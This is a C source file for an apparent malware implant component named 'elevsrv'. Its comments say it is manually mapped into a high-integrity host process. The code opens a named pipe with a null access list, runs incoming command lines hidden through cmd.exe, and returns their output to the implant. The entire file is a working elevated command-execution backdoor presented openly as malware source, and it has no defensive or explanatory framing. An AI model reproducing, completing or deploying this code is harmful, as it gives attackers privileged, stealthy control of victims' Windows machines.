// elevsrv — elevated pipe-host payload. Manually mapped (never on disk) into
// a dedicated High-IL host by the elev_pipe core module. Hosts
// \\.\pipe\amaris_yuri_is_kolibri, runs cmd.exe /c <command> lines sent by
// the implant, returns captured stdout+stderr. CRT-free + custom looping
// entry (/ENTRY:elevsrv_entry) — no mainCRTStartup (ExitProcess-on-return
// would kill the host), no CRT globals to init when entered via remote thread.

#include <windows.h>
#pragma comment(lib, "advapi32.lib")

#define ELEV_PIPE_NAME   "\\\\.\\pipe\\amaris_yuri_is_kolibri"
#define ELEV_PIPE_BUF    (256 * 1024)
#define ELEV_MAX_CMD     65536
#define ELEV_CHILD_TIMEOUT_MS  30000
#define ELEV_IDLE_DRAIN_MS     3000

static BOOL read_full(HANDLE h, void* buf, DWORD want) {
    DWORD done = 0;
    while (done < want) {
        DWORD chunk = 0;
        if (!ReadFile(h, (BYTE*)buf + done, want - done, &chunk, NULL) || chunk == 0) return FALSE;
        done += chunk;
    }
    return TRUE;
}
static BOOL write_full(HANDLE h, const void* buf, DWORD want) {
    DWORD done = 0;
    while (done < want) {
        DWORD chunk = 0;
        if (!WriteFile(h, (BYTE*)buf + done, want - done, &chunk, NULL) || chunk == 0) return FALSE;
        done += chunk;
    }
    return TRUE;
}

static char* build_cmdline(const char* cmd) {
    static const char prefix[] = "cmd.exe /C ";
    DWORD plen = (DWORD)(sizeof(prefix) - 1);
    DWORD clen = lstrlenA(cmd);
    char* out = (char*)HeapAlloc(GetProcessHeap(), 0, plen + clen + 1);
    if (!out) return NULL;
    DWORD i;
    for (i = 0; i < plen; i++)  out[i] = prefix[i];
    for (i = 0; i < clen; i++)  out[plen + i] = cmd[i];
    out[plen + clen] = '\0';
    return out;
}

static DWORD run_cmd(const char* cmd, BYTE** out) {
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE hRead = NULL, hWrite = NULL;
    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) return (DWORD)-1;

    char* cmdline = build_cmdline(cmd);
    if (!cmdline) { CloseHandle(hRead); CloseHandle(hWrite); return (DWORD)-1; }

    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = hWrite;
    si.hStdError  = hWrite;

    PROCESS_INFORMATION pi = { 0 };
    BOOL ok = CreateProcessA(NULL, cmdline, NULL, NULL, TRUE,
                             CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    HeapFree(GetProcessHeap(), 0, cmdline);
    CloseHandle(hWrite);
    if (!ok) { CloseHandle(hRead); return (DWORD)-1; }

    DWORD capacity = 8192, total = 0;
    BYTE* buf = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, capacity);
    if (!buf) { CloseHandle(hRead); CloseHandle(pi.hProcess); CloseHandle(pi.hThread); return (DWORD)-1; }

    DWORD idle_ms = 0;
    for (;;) {
        DWORD avail = 0;
        if (!PeekNamedPipe(hRead, NULL, 0, NULL, &avail, NULL)) break;
        if (avail > 0) {
            if (total + avail + 1 > capacity) {
                DWORD need = total + avail + 1;
                BYTE* grown = (BYTE*)HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, buf, need);
                if (!grown) break;
                buf = grown; capacity = need;
            }
            DWORD to_read = capacity - total - 1, got = 0;
            if (to_read > avail) to_read = avail;
            if (!ReadFile(hRead, buf + total, to_read, &got, NULL) || got == 0) break;
            total += got;
            idle_ms = 0;
            continue;
        }
        if (WaitForSingleObject(pi.hProcess, 100) == WAIT_OBJECT_0) {
            if (idle_ms == 0) idle_ms = 1;
            if (idle_ms >= ELEV_IDLE_DRAIN_MS) break;
            idle_ms += 100;
            continue;
        }
        if (total > 0 && idle_ms >= ELEV_CHILD_TIMEOUT_MS) break;
        idle_ms += 100;
    }

    CloseHandle(hRead);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    *out = buf;
    return total;
}

void WINAPI elevsrv_entry(void) {
    SECURITY_DESCRIPTOR sd;
    if (!InitializeSecurityDescriptor(&sd, SECURITY_DESCRIPTOR_REVISION) ||
        !SetSecurityDescriptorDacl(&sd, TRUE, NULL, FALSE)) {
        for (;;) Sleep(INFINITE);
    }
    SECURITY_ATTRIBUTES sa = { sizeof(sa), &sd, FALSE };

    for (;;) {
        HANDLE hPipe = CreateNamedPipeA(ELEV_PIPE_NAME,
                                        PIPE_ACCESS_DUPLEX,
                                        PIPE_TYPE_BYTE | PIPE_READMODE_BYTE |
                                            PIPE_WAIT | PIPE_REJECT_REMOTE_CLIENTS,
                                        1, ELEV_PIPE_BUF, ELEV_PIPE_BUF, 0, &sa);
        if (hPipe == INVALID_HANDLE_VALUE) { Sleep(2000); continue; }

        for (;;) {
            BOOL connected = ConnectNamedPipe(hPipe, NULL)
                             ? TRUE : (GetLastError() == ERROR_PIPE_CONNECTED);
            if (!connected) break;

            DWORD cmdLen = 0;
            if (!read_full(hPipe, &cmdLen, sizeof(cmdLen)) ||
                cmdLen == 0 || cmdLen > ELEV_MAX_CMD) {
                FlushFileBuffers(hPipe); DisconnectNamedPipe(hPipe); continue;
            }
            char* cmd = (char*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, cmdLen + 1);
            if (!cmd) { FlushFileBuffers(hPipe); DisconnectNamedPipe(hPipe); continue; }
            if (!read_full(hPipe, cmd, cmdLen)) {
                HeapFree(GetProcessHeap(), 0, cmd);
                FlushFileBuffers(hPipe); DisconnectNamedPipe(hPipe); continue;
            }
            cmd[cmdLen] = '\0';

            BYTE* output = NULL;
            DWORD outLen = run_cmd(cmd, &output);
            HeapFree(GetProcessHeap(), 0, cmd);
            if (outLen == (DWORD)-1 || !output) {
                static const char err[] = "elevsrv: command failed to execute\r\n";
                DWORD errLen = (DWORD)(sizeof(err) - 1);
                DWORD hdr = errLen;
                write_full(hPipe, &hdr, sizeof(hdr));
                write_full(hPipe, err, errLen);
            } else {
                DWORD hdr = outLen;
                write_full(hPipe, &hdr, sizeof(hdr));
                if (outLen > 0) write_full(hPipe, output, outLen);
            }
            HeapFree(GetProcessHeap(), 0, output);
            FlushFileBuffers(hPipe);
            DisconnectNamedPipe(hPipe);
        }
        CloseHandle(hPipe);
    }
}
